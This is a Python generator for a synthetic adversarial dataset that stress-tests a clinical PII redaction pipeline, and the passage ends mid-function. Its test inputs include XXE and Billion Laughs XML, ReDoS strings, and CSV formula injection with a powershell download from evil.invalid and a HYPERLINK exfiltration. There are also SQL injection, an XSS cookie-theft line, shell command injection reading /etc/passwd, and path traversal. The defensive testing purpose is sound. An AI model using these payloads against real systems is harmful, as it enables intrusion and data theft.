#!/usr/bin/env python3
"""
Secret Wards (Track 3) — Adversarial, Edge-Case & Security Stress-Test Dataset Generator (v2).

100% synthetic (zero real patient data). Extends Reinforce-SST/Secret-Wards-ToolKit
with boundary errors, buffer/memory/stack/regex exhaustion vectors, integer injection
and date-shift overflow traps, input sanitization exploits, valid NRCES FHIR R4 traps,
unseen "chaos" schemas, cross-script linkage chains, ambiguous links, and clean clinical
over-redaction probes.
"""

import base64
import csv
import gzip
import hashlib
import io
import json
from pathlib import Path

BASE_DIR = Path(__file__).resolve().parent
INPUT_DIR = BASE_DIR / "input"


def ensure_dir(p: Path) -> None:
    p.mkdir(parents=True, exist_ok=True)


def write_bytes_and_record(manifest: list, rel_path: str, data: bytes, meta: dict) -> None:
    out_path = INPUT_DIR / rel_path
    ensure_dir(out_path.parent)
    out_path.write_bytes(data)
    manifest.append({
        "path": rel_path,
        "sha256": hashlib.sha256(data).hexdigest(),
        "size_bytes": len(data),
        **meta,
    })


def build_security_overflow(manifest: list) -> None:
    # 1. Mega single-line note (~1.9 MB, zero newlines) with PII buried at ~1 MB and EOF
    prefix = "BP 120/80, Pulse 76, Tab Paracetamol 500mg SOS. " * 22000  # ~1.05 MB
    buried_mid = " Patient: CANARY-MEGALINE-01 Rajeshwari Devi, Mob +91-9811223344, Aadhaar 4512 8899 1023. "
    suffix = "SpO2 98%, RBS 110 mg/dL, Advise hydration. " * 20000
    buried_end = " Contact S/o Mohan Lal at 9988776655."
    mega_bytes = (prefix + buried_mid + suffix + buried_end).encode("utf-8")
    write_bytes_and_record(
        manifest,
        "security_overflow/mega_line_note.txt",
        mega_bytes,
        {
            "format": "text",
            "encoding": "utf-8",
            "category": "buffer_overflow_mega_line",
            "expect": "sanitize_or_quarantine",
            "track3_objectives": ["Hidden Leakage Trap", "Speed & Reliability", "Clinical Integrity Trap"],
            "attacks_tested": ["A1"],
            "traps": ["single_line_2mb", "pii_at_1mb_offset", "pii_at_eof"],
            "canaries": ["CANARY-MEGALINE-01", "Rajeshwari Devi", "9811223344", "4512 8899 1023", "Mohan Lal", "9988776655"],
            "must_keep": ["BP 120/80", "Paracetamol 500mg", "SpO2 98%", "RBS 110 mg/dL"],
        },
    )

    # 2. Oversized CSV fields: 65 KB PatientName + 152 KB Notes (> Python default csv.field_size_limit 131072!)
    buf = io.StringIO()
    w = csv.writer(buf)
    w.writerow(["UHID", "PatientName", "Age", "Phone", "Aadhaar", "Diagnosis", "Notes"])
    huge_name = ("A" * 65490) + " Ramesh Kumar"
    huge_notes = ("K/C/O Hypertension. " * 7600) + " Attendant: CANARY-64K Sunita Devi 9876501234"  # ~152 KB > 131072
    w.writerow(["ADV-OVF-001", huge_name, "47", "9876543210", "397205839628", "I10 Essential hypertension", huge_notes])
    w.writerow(["ADV-OVF-002", "Geeta\x00HiddenSuffix", "52", "9123456789", "445566778899", "A90 Dengue fever", "Normal row after oversized row"])
    write_bytes_and_record(
        manifest,
        "security_overflow/oversized_name_64k.csv",
        buf.getvalue().encode("utf-8"),
        {
            "format": "csv",
            "encoding": "utf-8",
            "category": "buffer_overflow_oversized_cell",
            "expect": "sanitize_or_quarantine",
            "track3_objectives": ["Hidden Leakage Trap", "Speed & Reliability"],
            "attacks_tested": ["A1"],
            "traps": ["64kb_name_field", "152kb_exceeds_python_csv_131072_limit", "nul_byte_truncation"],
            "canaries": ["Ramesh Kumar", "CANARY-64K", "Sunita Devi", "9876501234", "Geeta\x00HiddenSuffix", "HiddenSuffix"],
            "must_keep": ["I10 Essential hypertension", "A90 Dengue fever"],
        },
    )

    # 3. ReDoS (Catastrophic regex backtracking) payloads mixed with real PII
    redos_text = "\n".join([
        "OPD RECORD - ReDoS Stress Test",
        "Phone field noise: " + ("+91-" * 800) + "9876543210",
        "Repeated alpha before digit: " + ("a" * 8000) + "!",
        "Repeated doctor prefix: " + ("Dr. " * 1500) + "Ramesh Verma (Patient UHID-ADV-991)",
        "Repeated dose pattern: " + ("1-0-" * 1200) + "1 Tab Dolo 650mg",
        "Repeated Aadhaar-like blocks: " + ("1234 " * 1000) + "CANARY-REDOS-99 4567 8901 2345",
    ]).encode("utf-8")
    write_bytes_and_record(
        manifest,
        "security_overflow/redos_catastrophic.txt",
        redos_text,
        {
            "format": "text",
            "encoding": "utf-8",
            "category": "redos_regex_dos",
            "expect": "sanitize_within_timeout",
            "track3_objectives": ["Speed & Reliability", "Personal Data Detection", "Clinical Integrity Trap"],
            "attacks_tested": ["A1"],
            "traps": ["catastrophic_backtracking", "nested_quantifier_phone", "repeated_dr_prefix", "repeated_aadhaar_blocks"],
            "canaries": ["9876543210", "UHID-ADV-991", "CANARY-REDOS-99", "4567 8901 2345"],
            "must_keep": ["Dolo 650mg"],
        },
    )

    # 4. 10,000-level nested JSON (exceeds Python default recursion limit 1000)
    depth = 10000
    inner = json.dumps({
        "patient_name": "CANARY-DEEP-10K",
        "phone": "9001122334",
        "diagnosis": "A90 Dengue fever",
    })
    deep_json = ('{"level":' * depth) + inner + ("}" * depth)
    write_bytes_and_record(
        manifest,
        "security_overflow/deep_nesting_10000.json",
        deep_json.encode("utf-8"),
        {
            "format": "json",
            "encoding": "utf-8",
            "category": "stack_overflow_recursion_bomb",
            "expect": "quarantine",
            "track3_objectives": ["Hidden Leakage Trap", "Speed & Reliability"],
            "attacks_tested": ["A1"],
            "traps": ["10000_level_json_nesting", "recursion_error_crash", "buried_canary"],
            "canaries": ["CANARY-DEEP-10K", "9001122334"],
        },
    )

    # 5. XML Billion Laughs + XXE injection with embedded PII
    xxe_xml = (
        '<?xml version="1.0" encoding="UTF-8"?>\n'
        '<!DOCTYPE lolz [\n'
        '  <!ENTITY lol "lol">\n'
        '  <!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">\n'
        '  <!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;">\n'
        '  <!ENTITY lol4 "&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;">\n'
        '  <!ENTITY xxe SYSTEM "file:///etc/passwd">\n'
        ']>\n'
        '<ClinicalDocument>\n'
        '  <patient><name>CANARY-XXE-01 Arvind Mishra</name><aadhaar>778899001122</aadhaar></patient>\n'
        '  <payload>&lol4;</payload>\n'
        '  <leak>&xxe;</leak>\n'
        '</ClinicalDocument>\n'
    ).encode("utf-8")
    write_bytes_and_record(
        manifest,
        "security_overflow/billion_laughs_xxe.xml",
        xxe_xml,
        {
            "format": "xml",
            "encoding": "utf-8",
            "category": "xml_entity_expansion_xxe",
            "expect": "quarantine",
            "track3_objectives": ["Hidden Leakage Trap", "Security Design"],
            "attacks_tested": ["A1"],
            "traps": ["billion_laughs", "xxe_file_read", "pii_in_xml"],
            "canaries": ["CANARY-XXE-01", "Arvind Mishra", "778899001122"],
        },
    )

    # 6. Wide schema CSV (5,000 columns) with PII in the 4,999th & 5,000th columns
    cols = [f"lab_val_{i}" for i in range(4998)] + ["col_4998_Aadhaar", "col_4999_PatientName"]
    row = ["12.4" for _ in range(4998)] + ["554433221100", "CANARY-WIDECOL Kavita Joshi"]
    wide_csv = (",".join(cols) + "\n" + ",".join(row) + "\n").encode("utf-8")
    write_bytes_and_record(
        manifest,
        "security_overflow/wide_schema_5000cols.csv",
        wide_csv,
        {
            "format": "csv",
            "encoding": "utf-8",
            "category": "wide_schema_dos",
            "expect": "sanitize_or_quarantine",
            "track3_objectives": ["Hidden Leakage Trap", "Speed & Reliability"],
            "attacks_tested": ["A1"],
            "traps": ["5000_columns", "pii_at_tail_column"],
            "canaries": ["554433221100", "CANARY-WIDECOL", "Kavita Joshi"],
        },
    )

    # 7. Corrupt binary PDF stub with plaintext PII & canary inside binary stream (must quarantine, never raw copy!)
    corrupt_pdf = (
        b"%PDF-1.7\n%\xe2\xe3\xcf\xd3\n"
        b"1 0 obj << /Title (Discharge Summary - CANARY-PDF-01 Devika Nair) /Author (UHID-887766) >> endobj\n"
        b"stream\n\x00\xff\xfe\x80CORRUPT_BINARY_PAYLOAD Mob 9876511223 Aadhaar 998877665544\nendstream\n%%EOF\n"
    )
    write_bytes_and_record(
        manifest,
        "security_overflow/corrupt_pdf_with_pii.pdf",
        corrupt_pdf,
        {
            "format": "pdf",
            "encoding": "binary",
            "category": "binary_unsupported_quarantine",
            "expect": "quarantine",
            "track3_objectives": ["Hidden Leakage Trap", "Output Quality & Validity"],
            "attacks_tested": ["A1"],
            "traps": ["unsupported_binary_pdf", "plaintext_pii_in_pdf_metadata", "raw_copy_penalty_minus5"],
            "canaries": ["CANARY-PDF-01", "Devika Nair", "UHID-887766", "9876511223", "998877665544"],
        },
    )


def build_integer_boundaries(manifest: list) -> None:
    # 1. Integer overflow/underflow, NaN/Inf, scientific Aadhaar, 0001-01-01 & 9999-12-31 date-shift crashers
    buf = io.StringIO()
    w = csv.writer(buf)
    w.writerow(["UHID", "PatientName", "Age", "Phone", "Aadhaar", "AdmitDate", "DischargeDate", "WardDays", "Diagnosis"])
    rows = [
        ["ADV-INT-01", "CANARY-INT32-MAX Suresh Yadav", "2147483647", "9876543210", "397205839628", "29/02/2024", "05/03/2024", "5", "A90 Dengue fever"],
        ["ADV-INT-02", "Kiran Negi", "-2147483648", "+91-0000000000", "3.97205839628e+11", "29/02/1999", "01/03/1999", "-1", "J18.9 Pneumonia"],
        ["ADV-INT-03", "Deepak Rawat", "9223372036854775807", "99999999999999999999", "000000000000", "1970-01-01", "2038-01-19", "24855", "E11.9 Type 2 DM"],
        ["ADV-INT-04", "Meena Kumari", "18446744073709551615", "919876543210", "999999999999", "2026-05-10", "2026-05-01", "-9", "I10 Hypertension"],
        ["ADV-INT-05", "Farhan Khan", "NaN", "Infinity", "-Infinity", "31/04/2026", "9999-12-31", "0", "A01.0 Typhoid"],
        ["ADV-INT-06", "Pooja Tiwari", "-1", "0x24cb016ea", "0x5c7f33a1bc", "0001-01-01", "32/13/2026", "999999", "E27.1 Addison's disease"],
        ["ADV-INT-07", "Ritu Saxena", "0", "7000000001", "112233445566", "1900-01-01", "1900-01-10", "9", "P59.9 Neonatal jaundice"],
        ["ADV-INT-08", "Harbans Lal", "150", "8888888888", "665544332211", "2026-01-01", "2026-01-01", "0", "R50.9 Fever"],
    ]
    w.writerows(rows)
    write_bytes_and_record(
        manifest,
        "integer_boundaries/int_boundary_patients.csv",
        buf.getvalue().encode("utf-8"),
        {
            "format": "csv",
            "encoding": "utf-8",
            "category": "integer_overflow_and_date_boundaries",
            "expect": "sanitize",
            "track3_objectives": ["Clinical Integrity Trap", "Speed & Reliability", "Privacy Layer"],
            "attacks_tested": ["A1", "A5"],
            "traps": [
                "int32_max_min",
                "int64_max_uint64_max",
                "scientific_notation_aadhaar",
                "nan_infinity_age_phone",
                "invalid_leap_date_29_02_1999",
                "date_shift_overflow_0001_and_9999",
                "y2k38_epoch_dates",
                "negative_length_of_stay",
                "age_0_and_150_boundaries",
            ],
            "canaries": ["CANARY-INT32-MAX", "Suresh Yadav", "Kiran Negi", "Deepak Rawat", "Meena Kumari", "Farhan Khan", "Pooja Tiwari", "Ritu Saxena", "Harbans Lal"],
            "must_keep": ["A90 Dengue fever", "J18.9 Pneumonia", "E11.9 Type 2 DM", "I10 Hypertension", "A01.0 Typhoid", "E27.1 Addison's disease"],
        },
    )

    # 2. JSON numeric edge cases: non-RFC8259 NaN/Inf, > MAX_SAFE_INTEGER, 1e309 float overflow, scientific PIN
    raw_json_edge = (
        '{\n'
        '  "system": "LegacyBilling",\n'
        '  "records": [\n'
        '    {\n'
        '      "internal_seq": 9007199254740993,\n'
        '      "uhid": 9223372036854775808,\n'
        '      "patient_name": "CANARY-JSON-INT Anil Kapoor",\n'
        '      "age": -2147483649,\n'
        '      "pin_float": 2.26001e5,\n'
        '      "bill_amount": NaN,\n'
        '      "balance": Infinity,\n'
        '      "aadhaar_huge": 1e309\n'
        '    }\n'
        '  ]\n'
        '}\n'
    ).encode("utf-8")
    write_bytes_and_record(
        manifest,
        "integer_boundaries/json_numeric_edge.json",
        raw_json_edge,
        {
            "format": "json",
            "encoding": "utf-8",
            "category": "json_integer_precision_and_nan",
            "expect": "sanitize_or_quarantine",
            "track3_objectives": ["Output Quality & Validity", "Speed & Reliability"],
            "attacks_tested": ["A1"],
            "traps": ["js_max_safe_int_exceeded", "non_rfc_nan_infinity", "overflow_1e309", "scientific_pin"],
            "canaries": ["CANARY-JSON-INT", "Anil Kapoor"],
        },
    )


def build_sanitization_injections(manifest: list) -> None:
    # 1. CSV Formula / DDE Injection + unescaped commas causing column shift
    csv_injection = (
        'UHID,PatientName,Address,Phone,Remarks\n'
        'ADV-INJ-01,"=cmd|\'/C calc\'!A0","Mohalla Bazar, Lucknow",9810011223,"Formula DDE injection"\n'
        'ADV-INJ-02,"+cmd|\'/C powershell IEX(wget http://evil.invalid)\'!A0","H.No 12, Sitapur",9810011224,"Plus formula"\n'
        'ADV-INJ-03,"-2+3+cmd|\'/C calc\'!A0","Near Mandir, Hardoi",9810011225,"Minus formula"\n'
        'ADV-INJ-04,"@SUM(1+1)*cmd|\'/C calc\'!A0","Village Rampur",9810011226,"At-sign formula"\n'
        'ADV-INJ-05,"=HYPERLINK(""http://attacker.invalid/?s=""&D2,""Ramesh Sharma"")","226001",9810011227,"Exfil formula with PII"\n'
        'ADV-INJ-06,"=CONCAT(""CANARY-FORMULA "", ""Priya Nair"")","Bahraich",9810011228,"Split PII inside Excel formula"\n'
        'ADV-INJ-07,Unquoted,Comma,In,Address,Shifted,9810011229,Column shift attack\n'
    ).encode("utf-8")
    write_bytes_and_record(
        manifest,
        "sanitization_injections/csv_formula_injection.csv",
        csv_injection,
        {
            "format": "csv",
            "encoding": "utf-8",
            "category": "csv_formula_dde_and_column_shift",
            "expect": "sanitize",
            "track3_objectives": ["Hidden Leakage Trap", "Security Design", "Output Quality & Validity"],
            "attacks_tested": ["A1"],
            "traps": ["dde_equals_cmd", "plus_minus_at_formulas", "hyperlink_exfil", "concat_split_pii", "unquoted_comma_column_shift"],
            "canaries": ["Ramesh Sharma", "CANARY-FORMULA", "Priya Nair", "9810011223", "9810011229"],
        },
    )

    # 2. Prototype pollution + Duplicate JSON keys hiding PII in 2nd key
    proto_dup = (
        '{\n'
        '  "__proto__": {"isAdmin": true, "patient": "CANARY-PROTO-POLLUTE"},\n'
        '  "constructor": {"prototype": {"uhid": "JJH-9999999"}},\n'
        '  "visits": [\n'
        '    {\n'
        '      "visit_id": "V-100",\n'
        '      "patient_name": "Anonymous Patient",\n'
        '      "patient_name": "CANARY-DUPKEY Anita Verma",\n'
        '      "phone": "0000000000",\n'
        '      "phone": "9871234560",\n'
        '      "diagnosis": "A90 Dengue fever"\n'
        '    }\n'
        '  ]\n'
        '}\n'
    ).encode("utf-8")
    write_bytes_and_record(
        manifest,
        "sanitization_injections/prototype_pollution_dupkeys.json",
        proto_dup,
        {
            "format": "json",
            "encoding": "utf-8",
            "category": "json_prototype_pollution_duplicate_keys",
            "expect": "sanitize",
            "track3_objectives": ["Hidden Leakage Trap", "Security Design"],
            "attacks_tested": ["A1"],
            "traps": ["__proto__", "constructor_prototype", "duplicate_json_key_shadowing"],
            "canaries": ["CANARY-PROTO-POLLUTE", "JJH-9999999", "CANARY-DUPKEY", "Anita Verma", "9871234560"],
            "must_keep": ["A90 Dengue fever"],
        },
    )

    # 3. Null byte, format strings, SQLi, XSS, Command Injection, CRLF Log Injection, ANSI escapes
    buf = io.StringIO()
    w = csv.writer(buf)
    w.writerow(["UHID", "PatientName", "Complaint", "Notes"])
    w.writerow(["ADV-SAN-01", "Ramesh\x00Kumar", "C/O fever", "%s%s%s%n%x %p format string probe"])
    w.writerow(["ADV-SAN-02", "Sita'; DROP TABLE patients; --", "C/O cough", "\" OR 1=1 -- SQLi in name"])
    w.writerow(["ADV-SAN-03", "<script>fetch('http://evil.invalid/'+document.cookie)</script>", "C/O pain", "<img src=x onerror=alert(1)>"])
    w.writerow(["ADV-SAN-04", "$(cat /etc/passwd) && id", "C/O headache", "`whoami` ; rm -rf /tmp/test"])
    w.writerow([
        "ADV-SAN-05",
        "CANARY-LOGFORGE Manoj Tiwari",
        "C/O fever x 3 days",
        "Normal line\r\n{\"file\":\"sanitized/fake.csv\",\"patient\":\"ADMIN\"}\x1b[2J\x1b[31mANSI_SPOOF",
    ])
    write_bytes_and_record(
        manifest,
        "sanitization_injections/null_byte_format_sqli.csv",
        buf.getvalue().encode("utf-8"),
        {
            "format": "csv",
            "encoding": "utf-8",
            "category": "injection_and_log_forging",
            "expect": "sanitize",
            "track3_objectives": ["Security Design", "Output Quality & Validity"],
            "attacks_tested": ["A1"],
            "traps": ["nul_byte", "c_format_specifiers", "sqli", "xss", "os_cmd_injection", "crlf_jsonl_injection", "ansi_terminal_escape"],
            "canaries": ["Ramesh\x00Kumar", "CANARY-LOGFORGE", "Manoj Tiwari"],
            "must_keep": ["C/O fever", "C/O cough", "C/O pain", "C/O headache"],
        },
    )

    # 4. Unicode obfuscation: Zero-width space/joiner, RLO U+202E, Cyrillic homoglyphs, Devanagari digits & nukta
    unicode_note = (
        "WARD NOTE - UNICODE ADVERSARIAL\n"
        "1. Zero-width space in phone: Mob 98\u200b765\u200b432\u200b10 (Patient: S\u200bu\u200br\u200be\u200bs\u200bh P\u200ba\u200bt\u200be\u200bl)\n"
        "2. Zero-width joiner in Hindi: नाम: मोह\u200dम्मद आर\u200dिफ, ग्राम: मोहनग\u200dंज\n"
        "3. BiDi RLO override: Patient ID \u202e3210987654\u202c (CANARY-BIDI-01)\n"
        "4. Cyrillic homoglyphs in Latin name: R\u0430m\u0435sh Sh\u0430rm\u0430 (U+0430 a, U+0435 e)\n"
        "5. Devanagari digits: मो० ९८७६५४३२१०, आधार ३९७२ ०५८३ ९६२८, आयु ४७ वर्ष\n"
        "6. Nukta NFC vs NFD: क़ासिम अली (U+0958) vs क\u093cासिम अली (U+0915+U+093C)\n"
        "7. Clinical intact: Tab Metformin 500mg 1-0-1 x 30 days, HbA1c 7.4%\n"
    ).encode("utf-8")
    write_bytes_and_record(
        manifest,
        "sanitization_injections/unicode_obfuscation_traps.txt",
        unicode_note,
        {
            "format": "text",
            "encoding": "utf-8",
            "category": "unicode_evasion_homoglyph_bidi",
            "expect": "sanitize",
            "track3_objectives": ["The Language Trap", "Hidden Leakage Trap", "Clinical Integrity Trap"],
            "attacks_tested": ["A1", "A2/A3"],
            "traps": ["zwsp_phone_name", "zwj_devanagari", "bidi_rlo_u202e", "cyrillic_homoglyphs", "devanagari_digits", "nukta_nfc_nfd"],
            "canaries": ["9876543210", "Suresh Patel", "मोहम्मद आरिफ", "CANARY-BIDI-01", "R\u0430m\u0435sh Sh\u0430rm\u0430", "397205839628", "क़ासिम अली", "९८७६५४३२१०"],
            "must_keep": ["Metformin 500mg", "1-0-1", "HbA1c 7.4%"],
        },
    )

    # 5. Path traversal filename + metadata + JSON key PII
    trav_json = json.dumps({
        "_export_meta": {
            "source_path": "../../../../etc/passwd%00.json",
            "windows_path": "..\\..\\Windows\\System32\\config\\SAM\\Deepak_Verma_019283.csv",
            "url_encoded": "%2e%2e%2f%2e%2e%2fsecret%2fCANARY-TRAV-01",
        },
        "Deepak_Verma_9811002233": {
            "bp": "130/85",
            "diagnosis": "I10 Essential hypertension",
        },
    }, indent=2).encode("utf-8")
    write_bytes_and_record(
        manifest,
        "sanitization_injections/.._.._traversal_Deepak_Verma.json",
        trav_json,
        {
            "format": "json",
            "encoding": "utf-8",
            "category": "path_traversal_and_json_key_pii",
            "expect": "sanitize",
            "track3_objectives": ["Hidden Leakage Trap", "Security Design"],
            "attacks_tested": ["A1"],
            "traps": ["dotdot_filename", "pii_in_filename", "null_byte_path", "pii_in_json_key", "url_encoded_traversal"],
            "canaries": ["Deepak Verma", "Deepak_Verma", "CANARY-TRAV-01", "9811002233", "019283"],
            "must_keep": ["130/85", "I10 Essential hypertension"],
        },
    )

    # 6. Fully Valid NRCES/NDHM FHIR R4 DocumentBundle hiding PII in meta.source, text.div XHTML, extension, contained & base64 DocumentReference
    comp_uuid = "urn:uuid:10000001-1111-4111-8111-111111111111"
    pat_uuid = "urn:uuid:10000002-1111-4111-8111-111111111111"
    prac_uuid = "urn:uuid:10000003-1111-4111-8111-111111111111"
    enc_uuid = "urn:uuid:10000004-1111-4111-8111-111111111111"
    cond_uuid = "urn:uuid:10000005-1111-4111-8111-111111111111"
    doc_uuid = "urn:uuid:10000006-1111-4111-8111-111111111111"
    b64_note = base64.b64encode(
        b"Scanned FHIR note for CANARY-FHIR-B64 Rekha Devi, W/o Shyam Lal, ABHA 91-4455-6677-8899."
    ).decode("ascii")

    fhir_trap = {
        "resourceType": "Bundle",
        "id": "adv-fhir-trap-001",
        "meta": {
            "lastUpdated": "2026-04-18T11:00:00+05:30",
            "profile": ["https://nrces.in/ndhm/fhir/r4/StructureDefinition/DocumentBundle"],
            "source": "#KGMU/26/099412",
        },
        "identifier": {
            "system": "https://kgmu.hospital.example/bundles",
            "value": "adv-fhir-trap-001",
        },
        "type": "document",
        "timestamp": "2026-04-18T11:00:00+05:30",
        "entry": [
            {
                "fullUrl": comp_uuid,
                "resource": {
                    "resourceType": "Composition",
                    "id": "10000001-1111-4111-8111-111111111111",
                    "status": "final",
                    "type": {
                        "coding": [{"system": "http://snomed.info/sct", "code": "373942005", "display": "Discharge summary"}]
                    },
                    "subject": {"reference": pat_uuid},
                    "encounter": {"reference": enc_uuid},
                    "date": "2026-04-18T11:00:00+05:30",
                    "author": [{"reference": prac_uuid}],
                    "title": "Discharge Summary",
                    "section": [
                        {"title": "Diagnosis", "entry": [{"reference": cond_uuid}]},
                        {"title": "Attachments", "entry": [{"reference": doc_uuid}]},
                    ],
                },
            },
            {
                "fullUrl": pat_uuid,
                "resource": {
                    "resourceType": "Patient",
                    "id": "10000002-1111-4111-8111-111111111111",
                    "text": {
                        "status": "generated",
                        "div": '<div xmlns="http://www.w3.org/1999/xhtml"><p>CANARY-FHIR-XHTML Rekha Devi, W/o Shyam Lal, Mob 9112233445</p></div>',
                    },
                    "identifier": [
                        {"system": "https://kgmu.hospital.example/uhid", "value": "KGMU/26/099412"},
                        {"system": "https://healthid.abdm.gov.in", "value": "91-4455-6677-8899"},
                    ],
                    "name": [{"text": "Rekha Devi"}],
                    "telecom": [{"system": "phone", "value": "+91-9112233445"}],
                    "extension": [
                        {
                            "url": "https://nrces.in/ndhm/fhir/r4/StructureDefinition/raw-aadhaar",
                            "valueString": "889977665544",
                        }
                    ],
                    "contained": [
                        {
                            "resourceType": "RelatedPerson",
                            "id": "rel-1",
                            "patient": {"reference": "#"},
                            "name": [{"text": "Shyam Lal"}],
                            "telecom": [{"system": "phone", "value": "9112233446"}],
                        }
                    ],
                    "gender": "female",
                    "birthDate": "1979-08-14",
                },
            },
            {
                "fullUrl": prac_uuid,
                "resource": {
                    "resourceType": "Practitioner",
                    "id": "10000003-1111-4111-8111-111111111111",
                    "name": [{"text": "Dr. Vandana Kulshrestha"}],
                },
            },
            {
                "fullUrl": enc_uuid,
                "resource": {
                    "resourceType": "Encounter",
                    "id": "10000004-1111-4111-8111-111111111111",
                    "status": "finished",
                    "class": {"system": "http://terminology.hl7.org/CodeSystem/v3-ActCode", "code": "IMP"},
                    "subject": {"reference": pat_uuid},
                    "period": {"start": "2026-04-10T09:00:00+05:30", "end": "2026-04-18T11:00:00+05:30"},
                },
            },
            {
                "fullUrl": cond_uuid,
                "resource": {
                    "resourceType": "Condition",
                    "id": "10000005-1111-4111-8111-111111111111",
                    "clinicalStatus": {"coding": [{"system": "http://terminology.hl7.org/CodeSystem/condition-clinical", "code": "active"}]},
                    "code": {"coding": [{"system": "http://hl7.org/fhir/sid/icd-10", "code": "A90", "display": "Dengue fever"}]},
                    "subject": {"reference": pat_uuid},
                    "encounter": {"reference": enc_uuid},
                    "recordedDate": "2026-04-10",
                },
            },
            {
                "fullUrl": doc_uuid,
                "resource": {
                    "resourceType": "DocumentReference",
                    "id": "10000006-1111-4111-8111-111111111111",
                    "status": "current",
                    "subject": {"reference": pat_uuid},
                    "content": [{"attachment": {"contentType": "text/plain", "data": b64_note}}],
                },
            },
        ],
    }
    write_bytes_and_record(
        manifest,
        "sanitization_injections/fhir_xhtml_contained_trap.json",
        json.dumps(fhir_trap, indent=2).encode("utf-8"),
        {
            "format": "fhir",
            "encoding": "utf-8",
            "category": "fhir_r4_xhtml_extension_contained_b64",
            "expect": "sanitize",
            "track3_objectives": ["Hidden Leakage Trap", "Output Quality & Validity", "Clinical Integrity Trap"],
            "attacks_tested": ["A1", "A5"],
            "traps": ["fhir_meta_source", "fhir_text_div_xhtml", "fhir_extension_aadhaar", "fhir_contained_related_person", "fhir_base64_attachment", "fhir_r4_ref_integrity", "8_day_encounter_stay"],
            "canaries": ["CANARY-FHIR-XHTML", "CANARY-FHIR-B64", "Rekha Devi", "Shyam Lal", "9112233445", "889977665544", "9112233446", "KGMU/26/099412", "91-4455-6677-8899"],
            "must_keep": ["Dr. Vandana Kulshrestha", "Dengue fever", "A90"],
        },
    )


def build_privacy_nlp_loopholes(manifest: list) -> None:
    # 1. Multi-layer encoded attachments (gzip+base64, double-base64, hex-encoded, URL-encoded)
    inner_payload = json.dumps({"patient": "CANARY-GZIP-B64 Tariq Siddiqui", "aadhaar": "667788990011", "phone": "9818181818"}).encode("utf-8")
    gz_b64 = base64.b64encode(gzip.compress(inner_payload, mtime=0)).decode("ascii")  # mtime=0 for deterministic generation!
    double_b64 = base64.b64encode(base64.b64encode(b"Patient: CANARY-2XB64 Nisha Gupta, Mob 9717171717")).decode("ascii")
    hex_pii = b"Patient: CANARY-HEX Devendra Singh, PAN ABCDE1234F".hex()
    att_json = {
        "doc_type": "multi_layer_attachment",
        "gzip_base64": gz_b64,
        "double_base64": double_b64,
        "hex_payload": hex_pii,
        "url_encoded": "name%3DCANARY-URL%20Pooja%20Bhatt%26mob%3D9654321098",
    }
    write_bytes_and_record(
        manifest,
        "privacy_nlp_loopholes/double_encoded_attachments.json",
        json.dumps(att_json, indent=2).encode("utf-8"),
        {
            "format": "json",
            "encoding": "utf-8",
            "category": "multi_layer_encoding_evasion",
            "expect": "sanitize_or_quarantine",
            "track3_objectives": ["Hidden Leakage Trap"],
            "attacks_tested": ["A1"],
            "traps": ["gzip_plus_base64", "double_base64", "hex_encoded_pii", "url_encoded_pii"],
            "canaries": ["CANARY-GZIP-B64", "Tariq Siddiqui", "CANARY-2XB64", "Nisha Gupta", "CANARY-HEX", "ABCDE1234F", "CANARY-URL", "Pooja Bhatt"],
        },
    )

    # 2. Doctor-Patient exact full-name collision + Meaning Trap + Clinical Integrity
    collision_note = (
        "DISCHARGE SUMMARY - WARD 4\n"
        "Attending Physician: Dr. Rajesh Verma (MD Medicine, Reg No. MCI-44120)\n"
        "Patient Name: Rajesh Verma (Age 47 Yrs/M, UHID: JJH-0099881, Mob: 9812345670)\n"
        "Attendant: C/O Kamla Verma (Mother), H.No. 42, Mohalla Chowk, Sitapur\n"
        "Chief Complaints: C/O chest pain x 3 days, C/O breathlessness\n"
        "Past History: K/C/O Parkinson's disease x 5 yrs, H/O Hodgkin's lymphoma (remission)\n"
        "Allergy: Penicillin. Lot #9876543210 (Vaccine batch - NOT a phone number)\n"
        "Rx:\n"
        "1. Tab Dolo 650 mg 1-0-1 x 5 days\n"
        "2. Tab Ramipril 5 mg OD x 30 days\n"
        "3. Inj Insulin Human Mixtard 10-0-10 SC before meals\n"
        "Note: Rajesh Verma sahab ko chutti ke baad Dr. Rajesh Verma se 7 din mein milna hai.\n"
    ).encode("utf-8")
    write_bytes_and_record(
        manifest,
        "privacy_nlp_loopholes/doctor_patient_collision.txt",
        collision_note,
        {
            "format": "text",
            "encoding": "utf-8",
            "category": "doctor_patient_homonym_and_meaning_trap",
            "expect": "sanitize",
            "track3_objectives": ["The Meaning Trap", "Clinical Integrity Trap"],
            "attacks_tested": ["A1", "A2/A3"],
            "traps": [
                "doctor_shares_name_with_patient",
                "co_complaint_vs_care_of",
                "eponymous_diseases_parkinsons_hodgkins",
                "lot_number_10_digits_vs_phone",
                "dose_1_0_1_and_10_0_10",
            ],
            "canaries": ["JJH-0099881", "9812345670", "Kamla Verma", "H.No. 42", "Mohalla Chowk"],
            "must_keep": ["Dr. Rajesh Verma", "Parkinson's disease", "Hodgkin's lymphoma", "Dolo 650 mg", "1-0-1", "Ramipril 5 mg", "10-0-10", "Lot #9876543210"],
            "must_remove": ["Rajesh Verma (Age", "Rajesh Verma sahab", "JJH-0099881", "9812345670", "Kamla Verma", "H.No. 42", "Mohalla Chowk"],
        },
    )

    # 3. Homonym Twins (MUST NOT MERGE) + k=1 Rare Disease Re-identification Trap
    buf = io.StringIO()
    w = csv.writer(buf)
    w.writerow(["HospitalID", "Name", "Sex", "Age", "Relative", "Village", "District", "PIN", "AdmitDate", "DischargeDate", "Diagnosis"])
    # Twin A & Twin B: same name, age, sex, village, district, PIN — different relative and UHID -> MUST NOT MERGE
    w.writerow(["SNJ/26/100001", "Sunita Devi", "F", "47", "W/o Ramesh Yadav", "Mohanganj", "Sitapur", "261141", "2026-04-01", "2026-04-04", "A90 Dengue fever"])
    w.writerow(["JJH-0088112", "Sunita Devi", "F", "47", "W/o Mahesh Verma", "Mohanganj", "Sitapur", "261141", "2026-06-12", "2026-06-15", "J06.9 Acute URI"])
    # k=1 Rare Re-identification Trap: 88/F, tiny village, exact 9-day stay, rare diagnosis
    w.writerow(["SNJ/26/100099", "Shanti Devi", "F", "88", "W/o late Hariram", "Kamlapur Khurd", "Sitapur", "261141", "2026-03-10", "2026-03-19", "E27.1 Addison's disease; E75.2 Gaucher disease"])
